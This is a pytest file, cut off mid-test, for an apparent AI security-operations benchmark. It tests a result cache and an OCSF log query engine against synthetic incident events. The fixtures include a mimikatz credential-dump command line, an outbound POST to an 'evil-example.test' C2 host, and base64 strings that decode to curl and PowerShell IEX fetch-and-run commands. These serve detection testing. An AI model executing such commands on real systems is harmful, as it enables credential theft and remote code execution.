"""Comprehensive unit tests for gateway.py, cache.py, query_engine.py, and cli.py."""

from __future__ import annotations

import json
from pathlib import Path
from typing import Any

import httpx
import pytest

from nano_bench.cache import (
    ResultCache,
    compute_cache_key,
    hash_scenario,
    hash_text,
    model_inference_params,
)
from nano_bench.cli import (
    _default_scenarios_dir,
    _select_ablation_arms,
    _select_models,
    _select_tracks,
    build_parser,
)
from nano_bench.cli import main as cli_main
from nano_bench.gateway import (
    ANTHROPIC_VERSION,
    USER_AGENT,
    GatewayClient,
    GatewayConfigError,
    GatewayHTTPError,
    ProviderConfig,
    ToolCall,
    estimate_cost_usd,
    load_model_registry,
    parse_anthropic_response,
    parse_openai_response,
    strip_markdown_fences,
)
from nano_bench.query_engine import (
    DetectionEvalResult,
    OcsfQueryEngine,
    evaluate_npl_rule,
    validate_readonly_sql,
)
from nano_bench.schema import (
    AblationArm,
    BaselineAnomalyPacket,
    BaselineDecision,
    CaseDisposition,
    CaseHandoff,
    EnrichmentTables,
    GroundTruthLabel,
    HuntBrief,
    ModelSpec,
    RunResult,
    Scenario,
    ScenarioGroundTruth,
    ScoreBreakdown,
    TokenUsage,
    TrackName,
)

# ── Shared Fixtures & Builders ──────────────────────────────────────────────────


def _make_model(
    *,
    model_id: str = "workers-ai/@cf/zai-org/glm-5.3",
    slug: str = "cf-glm-5.3",
    display_name: str = "GLM-5.3",
    provider: str = "workers-ai",
    family: str = "GLM",
    enabled: bool = True,
    temperature: float | None = 0.2,
    supports_temperature: bool = True,
    reasoning_effort: str | None = "low",
    input_per_1m: float = 0.45,
    output_per_1m: float = 1.80,
    base_url: str | None = None,
) -> ModelSpec:
    return ModelSpec(
        id=model_id,
        slug=slug,
        display_name=display_name,
        provider=provider,
        family=family,
        enabled=enabled,
        temperature=temperature,
        supports_temperature=supports_temperature,
        reasoning_effort=reasoning_effort,
        input_per_1m=input_per_1m,
        output_per_1m=output_per_1m,
        base_url=base_url,
    )


def _sample_events() -> list[dict[str, Any]]:
    return [
        {
            "id": "evt-001",
            "time": 1764583200000,
            "class_uid": 1007,
            "category_uid": 1,
            "activity_id": 1,
            "status_id": 1,
            "severity_id": 4,
            "metadata": {"log_source": "crowdstrike"},
            "device": {"hostname": "wkst-fin-04"},
            "src_endpoint": {"ip": "10.10.4.22", "hostname": "wkst-fin-04"},
            "actor": {
                "user": {"name": "jdoe", "email_addr": "jdoe@corp.local"},
            },
            "process": {
                "name": "powershell.exe",
                "cmd_line": "powershell.exe -enc SQBFAFgA... mimikatz sekurlsa::logonpasswords",
                "parent_process": {"name": "winword.exe"},
            },
            "file": {
                "path": "C:\\Users\\jdoe\\AppData\\Local\\Temp\\m.exe",
                "name": "m.exe",
                "hashes": [{"algorithm": "SHA-256", "algorithm_id": 3, "value": "deadbeef" * 8}],
            },
            "message": "Suspicious PowerShell credential dump execution on wkst-fin-04",
        },
        {
            "id": "evt-002",
            "timestamp": "2025-12-01T10:02:00Z",
            "class_uid": 4003,
            "category_uid": 4,
            "activity_id": 1,
            "status_id": 1,
            "severity_id": 3,
            "metadata.log_source": "zeek_dns",
            "src_endpoint.ip": "10.10.4.22",
            "dst_endpoint.ip": "198.51.100.77",
            "dst_endpoint.port": 53,
            "device.hostname": "wkst-fin-04",
            "actor.user.name": "jdoe",
            "query.hostname": "c2-drop.evil-example.test",
            "message": "DNS query to suspicious domain c2-drop.evil-example.test",
        },
        {
            "id": "evt-003",
            "timestamp": "2025-12-01T10:05:00Z",
            "class_uid": 4002,
            "category_uid": 4,
            "activity_id": 1,
            "status_id": 1,
            "severity_id": 2,
            "metadata.log_source": "proxy",
            "src_endpoint.ip": "10.10.4.22",
            "dst_endpoint.ip": "198.51.100.77",
            "dst_endpoint.port": 443,
            "actor.user.name": "jdoe",
            "http_request": {
                "http_method": "POST",
                "url": {"url_string": "https://c2-drop.evil-example.test/upload"},
            },
            "http_response": {"code": 200},
            "message": "Outbound HTTPS POST to external server",
        },
        {
            "id": "evt-004",
            "timestamp": "2025-12-01T10:10:00Z",
            "class_uid": 6003,
            "category_uid": 6,
            "activity_id": 1,
            "status_id": 1,
            "severity_id": 1,
            "metadata": {"log_source": "aws_cloudtrail"},
            "src_endpoint": {"ip": "203.0.113.10"},
            "actor": {"user": {"name": "svc-deploy", "email_addr": "deploy@corp.local"}},
            "user": {"name": "svc-deploy"},
            "api": {"operation": "AssumeRole", "service": {"name": "sts"}},
            "cloud": {"account": {"uid": "123456789012"}, "region": "us-east-1"},
            "message": "Routine deployment AssumeRole call",
        },
        {
            "id": "evt-005",
            "timestamp": "2025-12-01T10:12:00Z",
            "class_uid": 1007,
            "category_uid": 1,
            "activity_id": 1,
            "status_id": 1,
            "severity_id": 1,
            "metadata": {"log_source": "crowdstrike"},
            "device": {"hostname": "wkst-eng-01"},
            "src_endpoint": {"ip": "10.10.8.15"},
            "actor": {"user": {"name": "asmith", "email_addr": "asmith@corp.local"}},
            "process": {
                "name": "cmd.exe",
                "cmd_line": "cmd.exe /c whoami",
                "parent_process": {"name": "explorer.exe"},
            },
            "message": "Routine command shell check; note SQL word DROP in benign log text",
        },
    ]


def _make_scenario(scenario_id: str = "ta0006-tp-01") -> Scenario:
    return Scenario(
        id=scenario_id,
        title="LSASS Credential Dumping via PowerShell",
        tactic_id="TA0006",
        tactic_name="Credential Access",
        technique_ids=["T1003.001"],
        pair_id="ta0006-pair-01",
        difficulty="medium",
        description="Test credential dumping scenario",
        log_sources=["crowdstrike", "zeek_dns"],
        baseline_handoff=BaselineAnomalyPacket(
            baseline_id="bl-01",
            baseline_name="Rare PowerShell child of Office",
            entity_type="user",
            entity_value="jdoe",
            peer_group="finance",
            window_start="2025-12-01T09:00:00Z",
            window_end="2025-12-01T11:00:00Z",
            observed_count=3,
            baseline_mean=0.05,
            baseline_stddev=0.1,
            z_score=12.4,
            history_days=30,
            novel_values=["powershell.exe"],
            prevalence_pct=0.2,
            summary="User jdoe spawned PowerShell from winword.exe",
        ),
        hunt_brief=HuntBrief(
            hunt_id="hunt-01",
            title="Hunt for Credential Access",
            hypothesis="Adversary dumping credentials via PowerShell",
            opening_query='actor.user.name="jdoe" | sort -timestamp',
            window_start="2025-12-01T09:00:00Z",
            window_end="2025-12-01T11:00:00Z",
            pivot_summary="Pivot on jdoe and wkst-fin-04",
        ),
        case_handoff=CaseHandoff(
            case_id="case-01",
            title="Suspicious PowerShell on wkst-fin-04",
            rule_name="Office Spawned PowerShell",
            initial_severity="high",
            entities=[{"type": "user", "value": "jdoe"}, {"type": "host", "value": "wkst-fin-04"}],
            trigger_summary="winword.exe spawned powershell.exe with encoded command",
            edr_context={"host": "wkst-fin-04", "sensor_status": "online", "isolated": False},
        ),
        events=_sample_events(),
        ground_truth=ScenarioGroundTruth(
            label=GroundTruthLabel.TRUE_POSITIVE,
            expected_baseline_decision=BaselineDecision.ESCALATE,
            expected_hunt_verdict="escalated",
            expected_case_disposition=CaseDisposition.TRUE_POSITIVE,
            expected_tactic_id="TA0006",
            expected_technique_ids=["T1003.001"],
            primary_entity="jdoe",
            required_evidence_ids=["evt-001"],
            allow_destructive_soar=True,
            rationale="Clear credential dumping attempt with C2 callback.",
        ),
    )


def _make_run_result(
    model: ModelSpec,
    track: TrackName,
    scenario: Scenario,
    cache_key: str,
    *,
    suite_version: str = "2027.01.v2",
    ablation_arm: AblationArm = AblationArm.NANO_FULL,
    trial_index: int = 0,
    status: str = "ok",
    error: str | None = None,
) -> RunResult:
    return RunResult(
        suite_version=suite_version,
        ablation_arm=ablation_arm,
        trial_index=trial_index,
        cache_key=cache_key,
        timestamp_utc="2026-12-28T11:00:00Z",
        model_id=model.id,
        model_slug=model.slug,
        model_display_name=model.display_name,
        provider=model.provider,
        track=track,
        scenario_id=scenario.id,
        tactic_id=scenario.tactic_id,
        tactic_name=scenario.tactic_name,
        ground_truth_label=scenario.ground_truth.label,
        status=status,
        error=error,
        raw_decision={"decision": "escalate"} if status == "ok" else {},
        scores=ScoreBreakdown(
            overall=0.95 if status == "ok" else 0.0,
            decision_correct=(status == "ok"),
            decision_score=1.0 if status == "ok" else 0.0,
        ),
        usage=TokenUsage(prompt_tokens=500, completion_tokens=150, cost_usd=0.001, api_calls=1),
    )


# ── 1. Cache Tests ──────────────────────────────────────────────────────────────


class TestResultCache:
    def test_compute_cache_key_deterministic_and_sensitive(self) -> None:
        inf = {"temperature": 0.2, "max_tokens": 4096, "reasoning_effort": "low"}
        k1 = compute_cache_key(
            "2027.01.v2",
            "m1",
            TrackName.BASELINE_TRIAGE,
            "sc1",
            "ph1",
            "sh1",
            ablation_arm=AblationArm.NANO_FULL,
            scorer_version="2.0.0",
            trial_index=0,
            inference_params=inf,
            mock=False,
        )
        k2 = compute_cache_key(
            "2027.01.v2",
            "m1",
            "baseline_triage",
            "sc1",
            "ph1",
            "sh1",
            ablation_arm="nano_full",
            scorer_version="2.0.0",
            trial_index=0,
            inference_params={"reasoning_effort": "low", "max_tokens": 4096, "temperature": 0.2},
            mock=False,
        )
        assert k1 == k2
        assert len(k1) == 16
        assert all(c in "0123456789abcdef" for c in k1)

        # Sensitivity to every reproducibility dimension
        assert k1 != compute_cache_key("2026.12.v1", "m1", "baseline_triage", "sc1", "ph1", "sh1", inference_params=inf)
        assert k1 != compute_cache_key("2027.01.v2", "m2", "baseline_triage", "sc1", "ph1", "sh1", inference_params=inf)
        assert k1 != compute_cache_key("2027.01.v2", "m1", "autonomous_hunt", "sc1", "ph1", "sh1", inference_params=inf)
        assert k1 != compute_cache_key("2027.01.v2", "m1", "baseline_triage", "sc1", "ph2", "sh1", inference_params=inf)
        assert k1 != compute_cache_key("2027.01.v2", "m1", "baseline_triage", "sc1", "ph1", "sh2", inference_params=inf)
        assert k1 != compute_cache_key("2027.01.v2", "m1", "baseline_triage", "sc1", "ph1", "sh1", ablation_arm=AblationArm.RAW, inference_params=inf)
        assert k1 != compute_cache_key("2027.01.v2", "m1", "baseline_triage", "sc1", "ph1", "sh1", scorer_version="2.1.0", inference_params=inf)
        assert k1 != compute_cache_key("2027.01.v2", "m1", "baseline_triage", "sc1", "ph1", "sh1", trial_index=1, inference_params=inf)
        assert k1 != compute_cache_key("2027.01.v2", "m1", "baseline_triage", "sc1", "ph1", "sh1", inference_params={"temperature": 0.7, "max_tokens": 4096, "reasoning_effort": "low"})
        assert k1 != compute_cache_key("2027.01.v2", "m1", "baseline_triage", "sc1", "ph1", "sh1", inference_params=inf, mock=True)

        # Backward-compatible 6-arg call still works with defaults
        k_default = compute_cache_key("2027.01.v2", "m1", "baseline_triage", "sc1", "ph1", "sh1")
        assert len(k_default) == 16

    def test_atomic_put_get_and_v2_trial_path_layout(self, tmp_path: Path) -> None:
        cache = ResultCache(tmp_path / "results")
        model = _make_model()
        scenario = _make_scenario()
        key = compute_cache_key(
            "2027.01.v2",
            model.id,
            TrackName.CASE_SHADOW,
            scenario.id,
            "p",
            "s",
            ablation_arm=AblationArm.LEDGER,
            trial_index=2,
            inference_params=model_inference_params(model),
        )
        rr = _make_run_result(
            model,
            TrackName.CASE_SHADOW,
            scenario,
            key,
            ablation_arm=AblationArm.LEDGER,
            trial_index=2,
        )

        saved_path = cache.put(rr)
        expected_path = (
            tmp_path
            / "results"
            / "2027.01.v2"
            / "ledger"
            / "cf-glm-5.3"
            / "case_shadow"
            / "ta0006-tp-01"
            / "trial_2.json"
        )
        assert saved_path == expected_path
        assert expected_path.is_file()
        assert list(expected_path.parent.glob("*.tmp")) == []

        loaded = cache.get(
            "2027.01.v2",
            model.slug,
            TrackName.CASE_SHADOW,
            scenario.id,
            key,
            ablation_arm=AblationArm.LEDGER,
            trial_index=2,
        )
        assert loaded is not None
        assert loaded.cache_key == key
        assert loaded.ablation_arm == AblationArm.LEDGER
        assert loaded.trial_index == 2
        assert loaded.scores.overall == 0.95

        # Mismatched cache key, ablation arm, or trial_index returns None
        assert cache.get("2027.01.v2", model.slug, TrackName.CASE_SHADOW, scenario.id, "deadbeef", ablation_arm=AblationArm.LEDGER, trial_index=2) is None
        assert cache.get("2027.01.v2", model.slug, TrackName.CASE_SHADOW, scenario.id, key, ablation_arm=AblationArm.NANO_FULL, trial_index=2) is None
        assert cache.get("2027.01.v2", model.slug, TrackName.CASE_SHADOW, scenario.id, key, ablation_arm=AblationArm.LEDGER, trial_index=0) is None

    def test_error_and_scored_failure_persistence_fixes_survivor_bias(self, tmp_path: Path) -> None:
        cache = ResultCache(tmp_path / "results")
        model = _make_model()
        sc_ok = _make_scenario("sc-ok")
        sc_timeout = _make_scenario("sc-timeout")
        sc_malformed = _make_scenario("sc-malformed")
        sc_exhausted = _make_scenario("sc-exhausted")
        sc_http_err = _make_scenario("sc-http-err")
        scenarios = [sc_ok, sc_timeout, sc_malformed, sc_exhausted, sc_http_err]

        prompt_hashes = {TrackName.BASELINE_TRIAGE: hash_text("prompt-v2")}
        scenario_hashes = {s.id: hash_scenario(s) for s in scenarios}
        inf = model_inference_params(model)

        status_map = {
            "sc-ok": ("ok", None),
            "sc-timeout": ("timeout", "Timed out after 90s"),
            "sc-malformed": ("malformed", "Invalid JSON decision"),
            "sc-exhausted": ("turn_exhausted", "Exhausted 8 turns"),
            "sc-http-err": ("error", "HTTP 503 Service Unavailable"),
        }
        keys: dict[str, str] = {}
        for sc in scenarios:
            st, err = status_map[sc.id]
            k = compute_cache_key(
                "2027.01.v2",
                model.id,
                TrackName.BASELINE_TRIAGE,
                sc.id,
                prompt_hashes[TrackName.BASELINE_TRIAGE],
                scenario_hashes[sc.id],
                inference_params=inf,
            )
            keys[sc.id] = k
            saved = cache.put(
                _make_run_result(model, TrackName.BASELINE_TRIAGE, sc, k, status=st, error=err)
            )
            assert saved.is_file()

        # ALL 5 attempts (including error/timeout/malformed/turn_exhausted) are persisted & loaded
        loaded_all = cache.load_all("2027.01.v2")
        assert len(loaded_all) == 5
        assert {r.status for r in loaded_all} == {"ok", "timeout", "malformed", "turn_exhausted", "error"}

        # Default get(): ok + timeout + malformed + turn_exhausted are cached (fixing survivor bias);
        # transient HTTP status="error" returns None so it can retry
        assert cache.get("2027.01.v2", model.slug, TrackName.BASELINE_TRIAGE, "sc-ok", keys["sc-ok"]) is not None
        assert cache.get("2027.01.v2", model.slug, TrackName.BASELINE_TRIAGE, "sc-timeout", keys["sc-timeout"]) is not None
        assert cache.get("2027.01.v2", model.slug, TrackName.BASELINE_TRIAGE, "sc-malformed", keys["sc-malformed"]) is not None
        assert cache.get("2027.01.v2", model.slug, TrackName.BASELINE_TRIAGE, "sc-exhausted", keys["sc-exhausted"]) is not None
        assert cache.get("2027.01.v2", model.slug, TrackName.BASELINE_TRIAGE, "sc-http-err", keys["sc-http-err"]) is None

        # retry_transient=True also retries timeout
        assert cache.get("2027.01.v2", model.slug, TrackName.BASELINE_TRIAGE, "sc-timeout", keys["sc-timeout"], retry_transient=True) is None
        assert cache.get("2027.01.v2", model.slug, TrackName.BASELINE_TRIAGE, "sc-malformed", keys["sc-malformed"], retry_transient=True) is not None

        # Default plan_pending: 4 cached (ok + 3 scored failures), 1 pending (transient HTTP error)
        pending_def, cached_def = cache.plan_pending(
            models=[model],
            tracks=[TrackName.BASELINE_TRIAGE],
            scenarios=scenarios,
            suite_version="2027.01.v2",
            prompt_hashes=prompt_hashes,
            scenario_hashes=scenario_hashes,
            new_models_only=True,
        )
        assert [w.scenario.id for w in pending_def] == ["sc-http-err"]
        assert {c.scenario_id for c in cached_def} == {"sc-ok", "sc-timeout", "sc-malformed", "sc-exhausted"}

        # retry_errors=True (--retry-errors): re-runs ALL 4 non-ok cells, keeps only sc-ok
        pending_re, cached_re = cache.plan_pending(
            models=[model],
            tracks=[TrackName.BASELINE_TRIAGE],
            scenarios=scenarios,
            suite_version="2027.01.v2",
            prompt_hashes=prompt_hashes,
            scenario_hashes=scenario_hashes,
            retry_errors=True,
        )
        assert {w.scenario.id for w in pending_re} == {"sc-timeout", "sc-malformed", "sc-exhausted", "sc-http-err"}
        assert [c.scenario_id for c in cached_re] == ["sc-ok"]

    def test_new_models_only_multi_trial_and_ablation_planning(self, tmp_path: Path) -> None:
        cache = ResultCache(tmp_path / "results")
        m_existing = _make_model(model_id="workers-ai/@cf/zai-org/glm-5.3", slug="cf-glm-5.3")
        m_new_claude = _make_model(
            model_id="anthropic/claude-sonnet-5",
            slug="claude-sonnet-5",
            display_name="Claude Sonnet 5",
            provider="anthropic",
            family="Claude",
        )
        sc1 = _make_scenario("sc-1")
        tracks = [TrackName.BASELINE_TRIAGE, TrackName.DETECTION_ENGINEERING]
        prompt_hashes = {t: hash_text(f"p-{t.value}") for t in tracks}
        scenario_hashes = {sc1.id: hash_scenario(sc1)}

        # Cache m_existing for 2 trials in AblationArm.RAW
        for t in tracks:
            for trial in range(2):
                k = compute_cache_key(
                    "2027.01.v2",
                    m_existing.id,
                    t,
                    sc1.id,
                    prompt_hashes[t],
                    scenario_hashes[sc1.id],
                    ablation_arm=AblationArm.RAW,
                    trial_index=trial,
                    inference_params=model_inference_params(m_existing),
                )
                cache.put(
                    _make_run_result(
                        m_existing,
                        t,
                        sc1,
                        k,
                        ablation_arm=AblationArm.RAW,
                        trial_index=trial,
                        status="ok",
                    )
                )

        # Plan with trials=3 and new_models_only=True in RAW arm:
        # m_existing skips trials 0 & 1 (4 cached), schedules only trial 2 (2 pending)
        # m_new_claude schedules all 6 (2 tracks * 3 trials)
        pending, cached = cache.plan_pending(
            models=[m_existing, m_new_claude],
            tracks=tracks,
            scenarios=[sc1],
            suite_version="2027.01.v2",
            prompt_hashes=prompt_hashes,
            scenario_hashes=scenario_hashes,
            new_models_only=True,
            ablation_arm=AblationArm.RAW,
            trials=3,
        )
        assert len(cached) == 4
        assert len(pending) == 8
        assert sum(1 for w in pending if w.model.slug == "cf-glm-5.3" and w.trial_index == 2) == 2
        assert sum(1 for w in pending if w.model.slug == "claude-sonnet-5") == 6
        assert all(w.ablation_arm == AblationArm.RAW for w in pending)

        # Different ablation arm (OCSF) has 0 cache hits from RAW
        pending_ocsf, cached_ocsf = cache.plan_pending(
            models=[m_existing],
            tracks=tracks,
            scenarios=[sc1],
            suite_version="2027.01.v2",
            prompt_hashes=prompt_hashes,
            scenario_hashes=scenario_hashes,
            ablation_arm=AblationArm.OCSF,
            trials=2,
        )
        assert len(cached_ocsf) == 0
        assert len(pending_ocsf) == 4

    def test_cache_invalidates_on_prompt_scenario_or_inference_param_change(self, tmp_path: Path) -> None:
        cache = ResultCache(tmp_path / "results")
        model = _make_model(temperature=0.2, reasoning_effort="low")
        scenario = _make_scenario()
        p1 = {TrackName.BASELINE_TRIAGE: hash_text("prompt-v1")}
        s1 = {scenario.id: hash_text("scenario-v1")}

        k1 = compute_cache_key(
            "2027.01.v2",
            model.id,
            TrackName.BASELINE_TRIAGE,
            scenario.id,
            p1[TrackName.BASELINE_TRIAGE],
            s1[scenario.id],
            inference_params=model_inference_params(model),
        )
        cache.put(_make_run_result(model, TrackName.BASELINE_TRIAGE, scenario, k1))

        # Prompt hash changed -> invalidated
        p2 = {TrackName.BASELINE_TRIAGE: hash_text("prompt-v2")}
        pending, cached = cache.plan_pending(
            [model], [TrackName.BASELINE_TRIAGE], [scenario], "2027.01.v2", p2, s1
        )
        assert len(pending) == 1 and len(cached) == 0

        # Scenario hash changed -> invalidated
        s2 = {scenario.id: hash_text("scenario-v2")}
        pending, cached = cache.plan_pending(
            [model], [TrackName.BASELINE_TRIAGE], [scenario], "2027.01.v2", p1, s2
        )
        assert len(pending) == 1 and len(cached) == 0

        # Inference parameter changed (temperature 0.2 -> 0.5) -> invalidated!
        model_hot = _make_model(temperature=0.5, reasoning_effort="low")
        pending, cached = cache.plan_pending(
            [model_hot], [TrackName.BASELINE_TRIAGE], [scenario], "2027.01.v2", p1, s1
        )
        assert len(pending) == 1 and len(cached) == 0

        # Mock flag changed -> invalidated!
        pending, cached = cache.plan_pending(
            [model], [TrackName.BASELINE_TRIAGE], [scenario], "2027.01.v2", p1, s1, mock=True
        )
        assert len(pending) == 1 and len(cached) == 0

        # force=True bypasses cache even when everything matches
        pending, cached = cache.plan_pending(
            [model], [TrackName.BASELINE_TRIAGE], [scenario], "2027.01.v2", p1, s1, force=True
        )
        assert len(pending) == 1 and len(cached) == 0

    def test_load_all_reads_legacy_and_trial_files_with_strict_suite_isolation(self, tmp_path: Path) -> None:
        cache = ResultCache(tmp_path / "results")
        model = _make_model()
        sc = _make_scenario()

        # New v2 trial_0.json layout under two ablation arms
        cache.put(
            _make_run_result(
                model, TrackName.BASELINE_TRIAGE, sc, "a" * 16, suite_version="v2", ablation_arm=AblationArm.RAW
            )
        )
        cache.put(
            _make_run_result(
                model, TrackName.BASELINE_TRIAGE, sc, "b" * 16, suite_version="v2", ablation_arm=AblationArm.NANO_FULL
            )
        )

        # Legacy v1 flat <scenario_id>.json layout
        legacy_dir = tmp_path / "results" / "v1" / model.slug / "baseline_triage"
        legacy_dir.mkdir(parents=True, exist_ok=True)
        legacy_rr = _make_run_result(model, TrackName.BASELINE_TRIAGE, sc, "c" * 16, suite_version="v1")
        (legacy_dir / f"{sc.id}.json").write_text(legacy_rr.model_dump_json(indent=2), encoding="utf-8")

        # Corrupt JSON is skipped cleanly
        (legacy_dir / "corrupt.json").write_text("{not valid json", encoding="utf-8")

        assert len(cache.load_all("v1")) == 1
        assert len(cache.load_all("v2")) == 2
        assert len(cache.load_all("v2", ablation_arm=AblationArm.RAW)) == 1
        assert len(cache.load_all("v2", ablation_arm=AblationArm.NANO_FULL)) == 1
        assert len(cache.load_all(None)) == 3
        # Nonexistent suite NEVER falls back to v1 or v2!
        assert cache.load_all("v99-nonexistent") == []


# ── 2. Query Engine Tests ───────────────────────────────────────────────────────


class TestOcsfQueryEngine:
    def test_npl_filters_boolean_logic_wildcards_and_keywords(self) -> None:
        with OcsfQueryEngine(_sample_events(), {"host": "wkst-fin-04", "isolated": False}) as eng:
            # Exact quoted dotted field
            res = eng.search_npl('actor.user.name="jdoe"')
            assert res.ok
            assert res.total_matched == 3
            assert {r["id"] for r in res.rows} == {"evt-001", "evt-002", "evt-003"}

            # Wildcard match
            res_wc = eng.search_npl("process.name=*powershell*")
            assert res_wc.ok
            assert [r["id"] for r in res_wc.rows] == ["evt-001"]

            # IN filter + NOT
            res_in = eng.search_npl('metadata.log_source IN ("crowdstrike", "proxy") AND NOT actor.user.name=asmith')
            assert res_in.ok
            assert {r["id"] for r in res_in.rows} == {"evt-001", "evt-003"}

            # != filter
            res_neq = eng.search_npl("metadata.log_source=crowdstrike AND actor.user.name!=asmith")
            assert res_neq.ok
            assert [r["id"] for r in res_neq.rows] == ["evt-001"]

            # OR + parentheses + canonical OCSF numeric port
            res_or = eng.search_npl("(dst_endpoint.port=53 OR dst_endpoint.port=443) AND actor.user.name=jdoe")
            assert res_or.ok
            assert {r["id"] for r in res_or.rows} == {"evt-002", "evt-003"}

            # Bare keyword search across message / raw_event_json
            res_kw = eng.search_npl("sekurlsa")
            assert res_kw.ok
            assert [r["id"] for r in res_kw.rows] == ["evt-001"]

            # File SHA-256 extracted from OCSF hashes array
            res_sha = eng.search_npl(f'file.hashes.sha256={"deadbeef" * 8}')
            assert res_sha.ok
            assert [r["id"] for r in res_sha.rows] == ["evt-001"]

    @pytest.mark.parametrize(
        ("bad_field", "expected_canonical"),
        [
            ("src_ip", "src_endpoint.ip"),
            ("dst_ip", "dst_endpoint.ip"),
            ("command_line", "process.cmd_line"),
            ("cmd_line", "process.cmd_line"),
            ("user", "user.name"),
            ("host", "device.hostname"),
            ("domain", "query.hostname"),
            ("dns.question.name", "query.hostname"),
            ("sha256", "file.hashes.sha256"),
            ("event_type", "class_uid"),
            ("source_type", "metadata.log_source"),
        ],
    )
    def test_strict_ocsf_rejects_legacy_udm_and_ecs_aliases(
        self, bad_field: str, expected_canonical: str
    ) -> None:
        with OcsfQueryEngine(_sample_events(), strict_ocsf=True) as eng:
            res = eng.search_npl(f'{bad_field}="test"')
            assert not res.ok
            assert res.error is not None
            assert f"Invalid OCSF field '{bad_field}'" in res.error
            assert expected_canonical in res.error

            # Also rejected inside | table, | stats, and get_prevalence
            res_tbl = eng.search_npl(f"* | table id, {bad_field}")
            assert not res_tbl.ok
            assert f"Invalid OCSF field '{bad_field}'" in (res_tbl.error or "")

            prev = eng.get_prevalence(bad_field, "test")
            assert prev["ok"] is False
            assert f"Invalid OCSF field '{bad_field}'" in prev["error"]

        # Legacy mode (strict_ocsf=False) still allows aliases for backward compatibility
        with OcsfQueryEngine(_sample_events(), strict_ocsf=False) as legacy_eng:
            res_legacy = legacy_eng.search_npl('src_ip="10.10.4.22"')
            assert res_legacy.ok
            assert res_legacy.total_matched == 3

    def test_class_accurate_user_vs_actor_user_no_cross_population(self) -> None:
        events = [
            {
                "id": "evt_auth_1",
                "timestamp": "2027-01-10T10:00:00Z",
                "class_uid": 3002,
                "metadata.log_source": "okta",
                "user.name": "m.chen@acme.example",
                "message": "Authentication succeeded",
            },
            {
                "id": "evt_proc_1",
                "timestamp": "2027-01-10T10:05:00Z",
                "class_uid": 1007,
                "metadata.log_source": "crowdstrike",
                "actor.user.name": "m.chen@acme.example",
                "process.name": "bash",
                "message": "Process launch",
            },
        ]
        with OcsfQueryEngine(events, strict_ocsf=True) as eng:
            # Auth (3002) ONLY matches user.name, NOT actor.user.name
            r_user = eng.search_npl('user.name="m.chen@acme.example"')
            assert r_user.ok
            assert [r["id"] for r in r_user.rows] == ["evt_auth_1"]

            # Process (1007) ONLY matches actor.user.name, NOT user.name
            r_actor = eng.search_npl('actor.user.name="m.chen@acme.example"')
            assert r_actor.ok
            assert [r["id"] for r in r_actor.rows] == ["evt_proc_1"]

    def test_unmapped_column_and_base64_decode_in_sql_and_npl_eval(self) -> None:
        events = [
            {
                "id": "evt_b64_1",
                "timestamp": "2027-01-10T11:00:00Z",
                "class_uid": 1007,
                "metadata.log_source": "crowdstrike",
                "device.hostname": "wkst-ops-12",
                "actor.user.name": "jdoe",
                "process.name": "powershell.exe",
                "process.cmd_line": "powershell.exe -enc SQBFAFgAIABoAHQAdABwADoALwAvAGMAMgAuAGUAdgBpAGwALgB0AGUAcwB0AA==",
                "unmapped.encoded_blob": "Y3VybCBodHRwczovL2MyLmV2aWwudGVzdC9kcm9wLnNo",
                "unmapped.vendor_tag": "edr_script_block",
                "message": "PowerShell execution",
            },
            {
                "id": "evt_b64_2",
                "timestamp": "2027-01-10T11:05:00Z",
                "class_uid": 6003,
                "metadata.log_source": "aws_cloudtrail",
                "actor.user.name": "svc-ci",
                "api.operation": "GetSecretValue",
                "unmapped": {"request_params": {"secretId": "prod/db"}},
                "message": "API call",
            },
        ]
        with OcsfQueryEngine(events, strict_ocsf=True) as eng:
            # 1. SQL: unmapped column preserved + base64_decode() & native from_base64()
            sql_res = eng.run_sql(
                "SELECT id, unmapped, "
                "base64_decode(json_extract_string(unmapped, '$.encoded_blob')) AS decoded, "
                "decode(from_base64(json_extract_string(unmapped, '$.encoded_blob'))) AS raw_b64 "
                "FROM events WHERE id = 'evt_b64_1'"
            )
            assert sql_res.ok
            assert sql_res.rows[0]["decoded"] == "curl https://c2.evil.test/drop.sh"
            assert sql_res.rows[0]["raw_b64"] == "curl https://c2.evil.test/drop.sh"
            assert json.loads(sql_res.rows[0]["unmapped"])["vendor_tag"] == "edr_script_block"

            # Nested unmapped dict preserved too
            sql_nested = eng.run_sql(
                "SELECT json_extract_string(unmapped, '$.request_params.secretId') AS sec "
                "FROM events WHERE id = 'evt_b64_2'"
            )
            assert sql_nested.ok
            assert sql_nested.rows[0]["sec"] == "prod/db"

            # 2. nPL | eval with base64_decode + from_base64 + regex_extract on UTF-16LE PowerShell -enc
            npl_res = eng.search_npl(
                'class_uid=1007 | eval decoded=base64_decode(unmapped.encoded_blob), '
                'ps_b64=regex_extract(process.cmd_line, "-enc\\\\s+([A-Za-z0-9+/=]+)") '
                '| eval ps_decoded=from_base64(ps_b64) '
                '| where decoded=*c2.evil.test* '
                '| table id, decoded, ps_decoded'
            )
            assert npl_res.ok
            assert len(npl_res.rows) == 1
            assert npl_res.rows[0]["id"] == "evt_b64_1"
            assert npl_res.rows[0]["decoded"] == "curl https://c2.evil.test/drop.sh"
            assert "IEX http://c2.evil.test" in npl_res.rows[0]["ps_decoded"]

    def test_npl_pipe_stages(self) -> None:
        with OcsfQueryEngine(_sample_events()) as eng:
            # stats count by + sort + head
            res_stats = eng.search_npl("* | stats count by actor.user.name | sort -count | head 2")
            assert res_stats.ok
            assert len(res_stats.rows) == 2
            assert res_stats.rows[0]["actor.user.name"] == "jdoe"
            assert res_stats.rows[0]["count"] == 3

            # stats + where
            res_where = eng.search_npl("* | stats count by actor.user.name | where count > 1")
            assert res_where.ok
            assert len(res_where.rows) == 1
            assert res_where.rows[0]["actor.user.name"] == "jdoe"

            # dedup
            res_dedup = eng.search_npl("* | dedup actor.user.name")
            assert res_dedup.ok
            assert res_dedup.total_matched == 3

            # table with canonical OCSF field names
            res_table = eng.search_npl(
                'actor.user.name="jdoe" | sort -timestamp | table id, metadata.log_source, dst_endpoint.port'
            )
            assert res_table.ok
            assert list(res_table.rows[0].keys()) == ["id", "metadata.log_source", "dst_endpoint.port"]
            assert res_table.rows[0]["id"] == "evt-003"
            assert res_table.rows[0]["dst_endpoint.port"] == 443

            # Unsupported pipe returns clean error
            res_bad = eng.search_npl("* | bogus_stage foo=1")
            assert not res_bad.ok
            assert "Unsupported" in (res_bad.error or "")

            # Empty query matches all events; stats without `by`; multi-agg with dc()
            res_empty = eng.search_npl("")
            assert res_empty.ok
            assert res_empty.total_matched == 5

            res_total = eng.search_npl("* | stats count")
            assert res_total.ok
            assert res_total.rows == [{"count": 5}]

            res_dc = eng.search_npl(
